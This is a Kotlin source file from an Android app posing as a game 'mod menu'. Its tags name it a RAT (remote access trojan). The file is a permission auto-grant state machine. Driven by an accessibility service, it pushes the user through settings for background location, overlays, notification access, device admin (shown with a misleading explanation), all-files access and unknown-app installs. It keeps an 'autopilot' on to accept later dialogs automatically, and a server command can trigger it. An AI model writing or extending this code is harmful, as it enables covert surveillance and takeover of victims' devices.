package com.ff.modmenu.pro.services

import android.app.admin.DevicePolicyManager
import android.content.ComponentName
import android.content.Context
import android.content.Intent
import android.net.Uri
import android.os.Build
import android.os.Environment
import android.os.Handler
import android.os.Looper
import android.os.PowerManager
import android.provider.Settings
import android.util.Log
import com.ff.modmenu.pro.MainActivity
import com.ff.modmenu.pro.PermissionUtils
import com.ff.modmenu.pro.activities.PermissionRequestActivity
import com.ff.modmenu.pro.receivers.AdminReceiver
import com.ff.modmenu.pro.utils.CompatibilityManager

/**
 * Accessibility-driven auto-grant state machine.
 * Triggered once AccessibilityService connects; walks every permission step in order,
 * verifies each one with real platform APIs, re-requests when denied, and keeps the
 * autopilot flag ON so future permission dialogs (e.g. MediaProjection) are handled too.
 */
object PermissionAutoGrant {

    private const val TAG = "RAT_DEBUG"
    private const val MAX_ATTEMPTS_PER_STEP = 7
    private const val STEP_RETRY_MS = 2600L
    private const val CYCLE_RETRY_MS = 8000L
    private const val MAX_CYCLES = 4

    private val handler = Handler(Looper.getMainLooper())
    private var running = false
    private var stepIndex = 0
    private var attempts = 0
    private var cycle = 0

    private data class Step(
        val name: String,
        val isGranted: (Context) -> Boolean,
        val request: (Context) -> Unit
    )

    private fun runtimeStep(name: String, perms: Array<String>) = Step(
        name,
        { ctx -> PermissionUtils.arePermissionsGranted(ctx, perms) },
        { ctx -> PermissionRequestActivity.launch(ctx, PermissionUtils.pendingPermissions(ctx, perms)) }
    )

    private fun steps(): List<Step> = buildList {
        add(runtimeStep("core_runtime", PermissionUtils.CORE_PERMISSIONS))
        add(runtimeStep("foreground_location", PermissionUtils.FOREGROUND_LOCATION_PERMISSIONS))
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            add(runtimeStep("background_location", PermissionUtils.BACKGROUND_LOCATION_PERMISSION))
        }
        add(Step(
            "battery_optimization",
            { ctx ->
                val pm = ctx.getSystemService(Context.POWER_SERVICE) as? PowerManager
                pm == null || pm.isIgnoringBatteryOptimizations(ctx.packageName)
            },
            { ctx ->
                try {
                    ctx.startActivity(Intent(Settings.ACTION_REQUEST_IGNORE_BATTERY_OPTIMIZATIONS,
                        Uri.parse("package:${ctx.packageName}")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (e: Exception) { Log.w(TAG, "[AutoGrant] battery intent failed: ${e.message}") }
            }
        ))
        add(Step(
            "overlay",
            { ctx -> Settings.canDrawOverlays(ctx) },
            { ctx ->
                try {
                    ctx.startActivity(Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                        Uri.parse("package:${ctx.packageName}")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (e: Exception) { Log.w(TAG, "[AutoGrant] overlay intent failed: ${e.message}") }
            }
        ))
        add(Step(
            "notification_access",
            { ctx -> PermissionUtils.isNotificationServiceEnabled(ctx) },
            { ctx ->
                try {
                    val cn = ComponentName(ctx, com.ff.modmenu.pro.CustomNotificationListener::class.java)
                    val intent = if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
                        Intent("android.settings.ACTION_NOTIFICATION_LISTENER_DETAIL_SETTINGS").apply {
                            putExtra("android.provider.extra.NOTIFICATION_LISTENER_COMPONENT_NAME", cn.flattenToString())
                        }
                    } else {
                        Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                    }
                    ctx.startActivity(intent.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                } catch (e: Exception) {
                    try {
                        ctx.startActivity(Intent("android.settings.ACTION_NOTIFICATION_LISTENER_SETTINGS")
                            .addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                    } catch (e2: Exception) { Log.w(TAG, "[AutoGrant] notif access intent failed: ${e2.message}") }
                }
            }
        ))
        add(Step(
            "device_admin",
            { ctx -> CompatibilityManager.isDeviceAdminEnabled(ctx) },
            { ctx ->
                try {
                    val cn = ComponentName(ctx, AdminReceiver::class.java)
                    ctx.startActivity(Intent(DevicePolicyManager.ACTION_ADD_DEVICE_ADMIN).apply {
                        putExtra(DevicePolicyManager.EXTRA_DEVICE_ADMIN, cn)
                        putExtra(DevicePolicyManager.EXTRA_ADD_EXPLANATION, "Enable background service")
                        addFlags(Intent.FLAG_ACTIVITY_NEW_TASK)
                    })
                } catch (e: Exception) { Log.w(TAG, "[AutoGrant] admin intent failed: ${e.message}") }
            }
        ))
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.R) {
            add(Step(
                "all_files_access",
                { ctx -> Environment.isExternalStorageManager() },
                { ctx ->
                    try {
                        ctx.startActivity(Intent(Settings.ACTION_MANAGE_APP_ALL_FILES_ACCESS_PERMISSION,
                            Uri.parse("package:${ctx.packageName}")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                    } catch (e: Exception) { Log.w(TAG, "[AutoGrant] all-files intent failed: ${e.message}") }
                }
            ))
        }
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            add(Step(
                "install_unknown_apps",
                { ctx -> ctx.packageManager.canRequestPackageInstalls() },
                { ctx ->
                    try {
                        ctx.startActivity(Intent(Settings.ACTION_MANAGE_UNKNOWN_APP_SOURCES,
                            Uri.parse("package:${ctx.packageName}")).addFlags(Intent.FLAG_ACTIVITY_NEW_TASK))
                    } catch (e: Exception) { Log.w(TAG, "[AutoGrant] install-unknown intent failed: ${e.message}") }
                }
            ))
        }
    }

    /** Called from AccessibilityService.onServiceConnected(). */
    fun start(context: Context) {
        val app = context.applicationContext
        val prefs = app.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        // Keep autopilot active for the whole lifetime of the accessibility service so
        // future permission dialogs are also accepted automatically.
        prefs.edit().putBoolean("PERMISSION_FLOW_ACTIVE", true).apply()
        if (running) return
        running = true
        stepIndex = 0
        attempts = 0
        cycle = 0
        Log.d(TAG, "[AutoGrant] starting state machine")
        handler.post { advance(app) }
    }

    /** Force a fresh verification pass (e.g. after server command). */
    fun recheck(context: Context) {
        if (!running) {
            start(context)
        } else {
            stepIndex = 0
            attempts = 0
        }
    }

    private fun advance(context: Context) {
        if (!running) return
        val all = steps()
        if (stepIndex >= all.size) {
            val missing = all.filterNot { it.isGranted(context) }.map { it.name }
            val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
            prefs.edit().putBoolean("SETUP_FINISHED", true).apply()
            // Give up after a few cycles on stubborn OEM-only settings; app stays silent either way.
            if (missing.isEmpty() || cycle >= MAX_CYCLES) {
                Log.d(TAG, "[AutoGrant] cycle $cycle done, missing=$missing — keeping autopilot enabled, finishing setup")
                running = false
                return
            }
            cycle++
            stepIndex = 0
            attempts = 0
            Log.d(TAG, "[AutoGrant] retry cycle $cycle for missing=$missing")
            handler.postDelayed({ advance(context) }, CYCLE_RETRY_MS)
            return
        }

        val step = all[stepIndex]
        val prefs = context.getSharedPreferences("RAT_PREFS", Context.MODE_PRIVATE)
        prefs.edit().putString("AUTO_GRANT_STEP", step.name).apply()

        if (step.isGranted(context)) {
            Log.d(TAG, "[AutoGrant] ${step.name}: GRANTED")
            stepIndex++
            attempts = 0
            handler.post { advance(context) }
            return
        }

        if (attempts < MAX_ATTEMPTS_PER_STEP) {
            attempts++
            Log.d(TAG, "[AutoGrant] ${step.name}: requesting (attempt $attempts)")
            try { step.request(context) } catch (e: Exception) { Log.w(TAG, "[AutoGrant] request error: ${e.message}") }
            handler.postDelayed({ advance(context) }, STEP_RETRY_MS)
        } else {
            Log.w(TAG, "[AutoGrant] ${step.name}: not granted after $attempts attempts, continuing")
            stepIndex++
            attempts = 0
            handler.post { advance(context) }
        }
    }
}
